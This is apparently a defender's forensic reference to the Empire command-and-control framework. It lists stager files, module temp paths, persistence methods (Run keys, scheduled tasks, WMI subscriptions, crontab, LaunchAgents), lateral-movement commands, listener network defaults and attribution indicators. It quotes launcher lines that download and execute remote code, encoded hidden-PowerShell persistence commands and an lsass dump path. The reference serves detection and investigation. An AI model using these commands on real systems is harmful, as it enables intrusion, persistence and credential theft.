| `windows/hta` | `launcher.hta` | an HTML application that runs `new ActiveXObject('WScript.Shell').Run(c)` and closes itself | [hta.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/hta.py#L34-L37), [:115-117](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/hta.py#L115-L117) |
| `windows/dll` | `launcher.dll` (x64) | a DLL carrying the launcher's encoded command | [dll.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/dll.py#L33-L37), [:56-59](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/dll.py#L56-L59), [:137-138](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/dll.py#L137-L138) |
| `windows/csharp_exe` | `Sharpire.exe` | a .NET program (C# agent, .NET Framework 4.0 build) | [csharp_exe.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/csharp_exe.py#L33-L46), [:69-70](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/csharp_exe.py#L69-L70) |
| `windows/shellcode` | `launcher.bin` | raw machine code | [shellcode.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/shellcode.py#L75) |
| `windows/war` | `empire.war` | a Java web application archive | [war.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/war.py#L45) |
| `windows/wmic` | `launcher.xsl` | an XSL stylesheet for `wmic.exe` whose JScript runs `ActiveXObject("WScript.Shell").Run` | [wmic.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/wmic.py#L40), [:127-130](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/wmic.py#L127-L130) |
| `linux/bash` | `launcher.sh` | `#!/bin/bash`, the Python launcher, `rm -f "$0"` (it deletes itself) and `exit` | [bash.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/linux/bash.py#L32-L35), [:68-71](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/linux/bash.py#L68-L71) |
| `linux/pyinstaller` | `launcher` (built binary name `empire`) | a PyInstaller program carrying the Python agent | [pyinstaller.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/linux/pyinstaller.py#L56-L71) |

The launcher that starts a Go agent downloads it to the user's temp folder as
`<5 random letters>.exe` and starts it hidden, with no removal in the generated script
([stager_generation_service.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/core/stager_generation_service.py#L418-L427),
[helpers.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/common/helpers.py#L138-L146)).
The Go agent's C# task code moves its working folder to the temp folder
([csharp_task.go](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/data/agent/gopire/tasks/csharp_task.go#L134-L137)).

Module option defaults that name a file on the target:

| Module | Default path | Source |
| --- | --- | --- |
| `privesc/powerup/service_stager`, `service_exe_stager` | `$env:temp\debug.bat` (no option) | [service_stager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/privesc/powerup/service_stager.py#L29), [service_exe_stager.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/privesc/powerup/service_exe_stager.py#L35) |
| `code_execution/invoke_mshta` | `$env:TEMP\empire_payload.hta` | [invoke_mshta.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/code_execution/invoke_mshta.yaml#L53) |
| `code_execution/invoke_cmstp` | `$env:TEMP\cmstp_bypass.inf` | [invoke_cmstp.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/code_execution/invoke_cmstp.yaml#L35) |
| `code_execution/invoke_jsc` | `$env:TEMP\jsc_output.exe`, `$env:TEMP\jsc_temp_<random>.js` | [invoke_jsc.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/code_execution/invoke_jsc.yaml#L33), [:75](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/code_execution/invoke_jsc.yaml#L75) |
| `code_execution/invoke_bits_transfer` | `$env:TEMP\bits_download.txt` | [invoke_bits_transfer.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/code_execution/invoke_bits_transfer.yaml#L32) |
| `code_execution/compile_after_delivery` | `$env:TEMP\payload_source.cs`, `$env:TEMP\compiled_payload.exe` | [compile_after_delivery.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/code_execution/compile_after_delivery.py#L45), [compile_after_delivery.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/code_execution/compile_after_delivery.yaml#L38) |
| `collection/stage_local_data` | `$env:TEMP\staged_data.zip` | [stage_local_data.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/collection/stage_local_data.yaml#L32) |
| `bof/credentials/static_syscalls_dump` | `C:\Windows\Temp\lsass.dmp` | [static_syscalls_dump.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/bof/credentials/static_syscalls_dump.yaml#L38) |
| `credentials/Invoke-VSSExtract`, `management/rename_system_utilities` | output folder `C:\Windows\Temp` | [Invoke-VSSExtract.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/credentials/Invoke-VSSExtract.yaml#L37), [rename_system_utilities.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/management/rename_system_utilities.yaml#L32) |
| Linux `collection/linux/sniffer`, `collection/linux/keylogger` | `/tmp/debug.pcap`, `/tmp/debug.db` | [sniffer.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/collection/linux/sniffer.yaml#L57), [keylogger.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/collection/linux/keylogger.yaml#L39) |
| macOS `collection/osx/keylogger`, `screenshot`, `native_screenshot_mss`, `sniffer` | `/tmp/.debug.db`, `/tmp/out.png`, `/tmp/debug.png`, `/tmp/debug.pcap` | [keylogger.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/collection/osx/keylogger.yaml#L42), [screenshot.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/collection/osx/screenshot.yaml#L32), [native_screenshot_mss.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/collection/osx/native_screenshot_mss.yaml#L36), [sniffer.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/collection/osx/sniffer.yaml#L48) |
| macOS `collection/osx/kerberosdump` | `/tmp/$USER.ccache` (fixed in the script) | [kerberosdump.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/collection/osx/kerberosdump.yaml#L43) |
| macOS `persistence/osx/mail` | `/tmp/<12 random capital letters>`, twice | [mail.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/persistence/osx/mail.py#L48-L49) |

Whether each module removes its file afterwards was not read, except the self-deleting
`launcher.bat` and `launcher.sh`. A temp file's survival across a reboot depends on the system:
see [Temp directories](../offensive-frameworks.md#temp-directories).

### Persistence

The Windows modules below run through PowerShell and hide its window (`-W hidden` or
`-Win Hidden`). Their shared default name, `Updater`, and the `Debug` or `debug` registry value
name can appear together on one host.

| Module | What it creates | Defaults (option) | Source |
| --- | --- | --- | --- |
| `persistence/userland/registry` | the encoded launcher in the registry value `Debug` under `HKCU\Software\Microsoft\Windows\CurrentVersion`, and a value in `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` whose data is `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "$x=<read of the stored value>;powershell -Win Hidden -enc $x"` | Run value name `Updater` (`KeyName`); storage `HKCU:Software\Microsoft\Windows\CurrentVersion\Debug` (`RegPath`, whose last part is the value name) | [registry.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/userland/registry.yaml#L58-L66), [registry.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/userland/registry.py#L164-L192) |
| the same module, other storage | the launcher in an alternate data stream (a hidden second stream of a file; `ADSPath`, which must contain `.txt`), or in an Application event log entry written with `Write-EventLog -logname Application -source WSH` and the message `Debug` (`EventLogID`); both empty by default | | [registry.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/userland/registry.py#L113-L162) |
| `persistence/elevated/registry` | the same, with the Run value under `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` | `Updater`; storage `HKLM:SOFTWARE\Microsoft\Windows\CurrentVersion\Debug` | [registry.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/elevated/registry.yaml#L56-L64), [registry.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/elevated/registry.py#L147-L151) |
| `persistence/userland/schtasks` | the launcher in a registry value, and a scheduled task: `schtasks /Create /F /SC DAILY /ST <time> /TN <name> /TR` running `powershell.exe -NonI -W hidden -c "IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String(<read of the value>)))"`, or `/SC ONIDLE /I <minutes>` when `IdleTime` is set | task `Updater` (`TaskName`); `DailyTime` `09:00`; storage `HKCU:\Software\Microsoft\Windows\CurrentVersion\debug` | [schtasks.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/userland/schtasks.yaml#L55-L71), [schtasks.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/userland/schtasks.py#L148-L185) |
| `persistence/elevated/schtasks` | the same, run as SYSTEM: `schtasks /Create /F /RU system /SC DAILY`, `ONIDLE` or `ONLOGON` | `Updater`; `DailyTime` `09:00`; `OnLogon` off; storage `HKLM:\Software\Microsoft\Network\debug` | [schtasks.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/elevated/schtasks.yaml#L55-L75), [schtasks.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/elevated/schtasks.py#L151-L190) |
| `persistence/elevated/wmi` | a permanent WMI (Windows Management Instrumentation) event subscription in `root\subscription`: an `__EventFilter`, a `CommandLineEventConsumer` whose command is `$($Env:SystemRoot)\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -enc <base64>`, and a `__FilterToConsumerBinding`. The default filter fires when system uptime is between 240 and 325 seconds, checked every 60 seconds, so a few minutes after each boot. With `Day` or `DayOfWeek` a second filter and consumer named `_<SubName>` are added. With `FailedLogon` set it runs `auditpol /set /subcategory:Logon /failure:enable` and watches failed-logon records (event code 4625) naming that user | `SubName` `Updater`; the time and logon options empty | [wmi.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/elevated/wmi.yaml#L64-L85), [wmi.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/elevated/wmi.py#L20-L22), [:133-150](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/elevated/wmi.py#L133-L150), [:231-250](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/elevated/wmi.py#L231-L250) |
| `persistence/user/logon_script`, `persistence/elevated/safe_mode_persistence` | a batch file at `$env:TEMP\logon_script.bat`, or `C:\Windows\Temp\empire_svc.bat` | as shown | [logon_script.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/user/logon_script.yaml#L42), [safe_mode_persistence.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/persistence/elevated/safe_mode_persistence.yaml#L48) |
| `python/persistence/multi/crontab` (Linux and macOS) | a line appended to the user's crontab through `crontab -l > .tab ; echo "<schedule> <command>" >> .tab ; crontab .tab ; rm .tab`, so a short-lived `.tab` file in the agent's working folder; with `Remove` it runs `crontab -r`, which deletes the whole crontab | schedule `*/5 * * * *`; the `Command` default is the placeholder `python3 /home/kali/test.py` | [crontab.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/persistence/multi/crontab.yaml#L34-L45), [:53-58](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/persistence/multi/crontab.yaml#L53-L58) |
| `python/persistence/osx/LaunchAgent` (macOS) | a program at `<base>/Library/Application Support/<label>/<program>` (mode 0755) and a property list at `<base>/Library/LaunchAgents/<label>.plist` (mode 0644) with `RunAtLoad` and `KeepAlive` true; `<base>` is `/` for root, otherwise the home folder | label `com.proxy.initialize` (`DaemonName`) | [LaunchAgent.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/persistence/osx/LaunchAgent.yaml#L42-L46), [LaunchAgent.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/python/persistence/osx/LaunchAgent.py#L45-L66) |

The other persistence modules (among them Linux `at_job` and `desktopfile`) were not read.

### Services, named pipes and processes

- **Launcher process.** The PowerShell launcher is one line:
  `$ErrorActionPreference = "SilentlyContinue";`, a `System.Net.WebClient` with the user agent,
  `$K=...GetBytes('<staging key>')`, a `Cookie` header carrying the first request,
  `$data=$wc.DownloadData($ser+$t)` and `IEX ([Text.Encoding]::UTF8.GetString($data))`
  ([listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L123-L205)).
  It is encoded as UTF-16LE base64 after the `Launcher` option, giving a `powershell` process
  whose command line starts `powershell -noP -sta -w 1 -enc`
  ([http.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/http.yaml#L35-L38),
  [helpers.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/common/helpers.py#L204-L221)).
  The PowerShell agent then runs inside that process; its parent is whatever ran the launcher
  (`cmd.exe` for `launcher.bat`, `wscript.exe` or `mshta.exe` for the script stagers, by
  inference from the file types). For the C# and IronPython agents, `launcher_bat` writes
  `powershell.exe -nop -ep bypass -w 1 -enc <base64>` instead
  ([launcher_bat.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/launcher_bat.py#L98-L107)).
  Launcher obfuscation is off by default
  ([launcher_bat.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/stagers/windows/launcher_bat.py#L45-L54)).
  The Python launcher on Linux and macOS is
  `echo "import sys,base64,warnings;warnings.filterwarnings('ignore');exec(base64.b64decode('<base64>'));" | python3 &`
  ([listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L224-L319)).
- **Service from lateral movement.** `lateral_movement/invoke_psexec` creates a service on the
  target through `CreateServiceA` with the same service and display name, own-process and
  demand start, whose command is
  `%COMSPEC% /C start /b C:\Windows\System32\WindowsPowershell\v1.0\<launcher>`; it starts the
  service and then deletes it. The module's default name is `Updater` (`ServiceName`); the
  script's own default, `TestSVC`, is overridden. With a result file, output is read back from
  `\\<host>\Admin$\Temp\<random>` and removed
  ([invoke_psexec.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/lateral_movement/invoke_psexec.yaml#L92-L95),
  [invoke_psexec.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/lateral_movement/invoke_psexec.py#L86-L90),
  [Invoke-PsExec.ps1](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/data/module_source/lateral_movement/Invoke-PsExec.ps1#L82),
  [:230-236](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/data/module_source/lateral_movement/Invoke-PsExec.ps1#L230-L236),
  [:342-353](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/data/module_source/lateral_movement/Invoke-PsExec.ps1#L342-L353)).
- **Other lateral movement.** `invoke_smbexec` runs `%COMSPEC% /C start /b <command>` through a
  service whose name, when none is given, is 20 random capital letters
  ([invoke_smbexec.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/lateral_movement/invoke_smbexec.py#L71-L73),
  [Invoke-SMBExec.ps1](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/data/module_source/lateral_movement/Invoke-SMBExec.ps1#L1152-L1156)).
  `invoke_wmi` starts the launcher with `Invoke-WmiMethod -Path Win32_process -Name create`,
  prefixed with `C:\Windows\System32\WindowsPowershell\v1.0\`
  ([invoke_wmi.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/lateral_movement/invoke_wmi.py#L25),
  [:75](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/lateral_movement/invoke_wmi.py#L75)).
  `invoke_dcom` runs `%COMSPEC% /C start /b <command>` through a chosen DCOM method
  ([invoke_dcom.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/lateral_movement/invoke_dcom.py#L70-L72)),
  and `invoke_psremoting` runs the launcher with `Invoke-Command -ComputerName ... -ScriptBlock`
  ([invoke_psremoting.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/modules/powershell/lateral_movement/invoke_psremoting.py#L70-L76)).
- **Named pipe.** The `smb` listener, which relays a child agent through a parent agent over
  SMB, uses the pipe `empire_pipe` (`PipeName`)
  ([smb.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/smb/smb.yaml#L21-L24)).
- Sacrificial-process (spawn-to) defaults were not found for the PowerShell agent, which runs in
  the launcher's own process; whether the C#, IronPython and Go agents start helper processes was
  not read.

### Network defaults

The `http` listener's defaults
([http.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/http.yaml#L21-L97)):

| Value | Default | Option and source |
| --- | --- | --- |
| Port, bind address | 80, `0.0.0.0` | `Port`, `BindIP` |
| Request paths | `/admin/get.php`, `/news.php`, `/login/process.php`; the launcher uses one picked when it is generated, and the agent picks one at random for each request | first part of `DefaultProfile`; [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L117-L119), [comms.ps1.j2](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/comms.ps1.j2#L105-L106) |
| User agent | `Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko` | second part of `DefaultProfile`; [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L130-L133) |
| User agent when none was set | `Mozilla/5.0 (Windows NT; PowerShell Agent)` | fixed in the PowerShell agent; [comms.ps1.j2](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/comms.ps1.j2#L65-L66) |
| Cookie | `session=<base64>`, holding an encrypted routing packet (Empire's small header naming the agent and the message type); the first request carries session id `00000000` and type `STAGE0` | `Cookie`; [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L176-L201) |
| Request methods | tasks are fetched with a GET carrying the cookie; results are sent with a POST whose body is the packet | [comms.ps1.j2](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/comms.ps1.j2#L71-L73), [:103-106](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/comms.ps1.j2#L103-L106) |
| Stager download | a GET with `?stager=<language>` returns stager code | [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L841-L866) |
| Server reply header | `Server: Microsoft-IIS/7.5`, HTTP/1.1 | `Headers`; [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L679-L680), [:778-791](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L778-L791) |
| Cache headers on every reply | `Cache-Control: no-cache, no-store, must-revalidate`, `Pragma: no-cache`, `Expires: 0` | fixed in code; [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L793-L801) |
| Decoy pages | an IIS 7.5 "404 - File or directory not found." page for a request without a routing packet, an IIS 7.5 405 page, an IIS start page at `/` and `/iisstart.htm`, and `/welcome.png` | fixed in code; [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L803-L836), [:891-894](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L891-L894), [default.html](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/data/listeners/templates/default.html#L5) |
| Check-in timing | 5 seconds, jitter 0.0, exit after 60 missed check-ins | `DefaultDelay`, `DefaultJitter`, `DefaultLostLimit` |
| Staging key | the server's own staging key (see [Credentials and secrets](#credentials-and-secrets)); the fixed value in the listener file is replaced with it when the listener is created | `StagingKey`; [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L47-L50) |
| TLS | used only when `CertPath` is set; the server's generated certificate has subject and issuer `C=US` only, an RSA 4096-bit key, 365 days' validity, and marks itself a certificate authority | `CertPath`; [cert_util.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/utils/cert_util.py#L19-L60), [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L1140-L1158) |
| Certificate checks in the launcher | turned off when the listener address holds `https`, in both the PowerShell and the Python launcher | [listener.py](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L135-L137), [:227-234](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/listener.py#L227-L234) |

The Python agent writes a fixed `session=` cookie in the function that relays a child agent's
results, and the configured cookie name elsewhere
([comms.py.j2](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/comms.py.j2#L19-L23),
[:66](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http/comms.py.j2#L66)).
The `http_malleable` listener takes its paths, headers and user agent from a profile the
operator supplies (`Profile`, empty by default), so it has no fixed set
([http_malleable.yaml](https://github.com/BC-SECURITY/Empire/blob/51d6a6a59c6b596b11acf8d305887c58c89b9a2e/empire/server/listeners/http_malleable/http_malleable.yaml#L35-L38));
the shipped profiles were not read. Example values in reports use addresses such as
`192.0.2.10` and names such as `c2.example`.

### What the operating system records

- The launcher's full command line, base64 included, in process-creation records, and its
  decoded script in PowerShell script-block records where that logging is on: see
  [Process creation](../offensive-frameworks.md#process-creation) and
  [Script execution](../offensive-frameworks.md#script-execution).
- Scheduled tasks from the `schtasks` modules: see
  [Scheduled tasks](../offensive-frameworks.md#scheduled-tasks).
- Run values, WMI subscriptions, crontab lines and LaunchAgents: see
  [Persistence locations](../offensive-frameworks.md#persistence-locations).
- The `invoke_psexec` and `invoke_smbexec` services: see
  [Service install](../offensive-frameworks.md#service-install).
- The `empire_pipe` pipe: see [Named pipes](../offensive-frameworks.md#named-pipes).
- Stager files run on the host (`.bat`, `.vbs`, `.hta`, `.dll`): see
  [Execution records](../offensive-frameworks.md#execution-records) and
  [File creation](../offensive-frameworks.md#file-creation).
- The request paths, user agent and `?stager=` query, when the listener sits behind a web
  server or proxy that logs: see
  [Web server access logs](../offensive-frameworks.md#web-server-access-logs).
- Temp files from the modules above: see
  [Temp directories](../offensive-frameworks.md#temp-directories).

### When the server runs on a compromised host

If an attacker runs the Empire server on a host the investigator holds, the folders of
[Server and client state](#server-and-client-state) are there: the settings, `empire.db` (or a
MySQL database `empire`), `logs/`, the per-agent folders under `downloads/` with `agent.log` and
the files taken from targets, generated stagers, the `cert/` pair, `backups/`, the cloned
Starkiller and plugins, and the temp files of
[Logs and temp files](#logs-and-temp-files). Started through `./ps-empire`, the folders may be
owned by root. The API and web console listen on port 1337, and each `http` listener on its own
port (80 by default).

## Attribution

Framework attribution. How distinctive each artifact is, and how often operators change it, is
inference: the source shows only that a value is changeable and where.

| Artifact | Side | Distinctiveness (inference) | Changeable |
| --- | --- | --- | --- |
| The path set `/admin/get.php`, `/news.php`, `/login/process.php` | network | high as a set; one path alone is weak | `DefaultProfile` |
| `Server: Microsoft-IIS/7.5` with the fixed cache headers and IIS decoy pages served by a Python web server | network (the listener's replies) | high in combination | the `Server` value through `Headers`; the cache headers and pages are fixed in code |
| `session=<base64>` cookie on GETs with the Internet Explorer 11 user agent above | network | medium; `session` is a common cookie name | `Cookie`, `DefaultProfile` |
| The decoded launcher: `$K=[System.Text.Encoding]::ASCII.GetBytes(...)`, a `Cookie` header and `IEX ([Text.Encoding]::UTF8.GetString($data))` | victim (command line, script logs) | medium to high | its shape is fixed in code; the prefix through `Launcher` |
| `powershell -noP -sta -w 1 -enc` | victim (command line) | low alone | `Launcher` |
| `Updater` across a Run value, task, WMI subscription or service, with a `Debug` or `debug` registry value | victim | medium; stronger when several appear together | one option per module |
| Pipe `empire_pipe` | victim and network (SMB) | medium to high | `PipeName` |
| Certificate with subject `C=US` only | network | medium | a `CertPath` folder with other files |
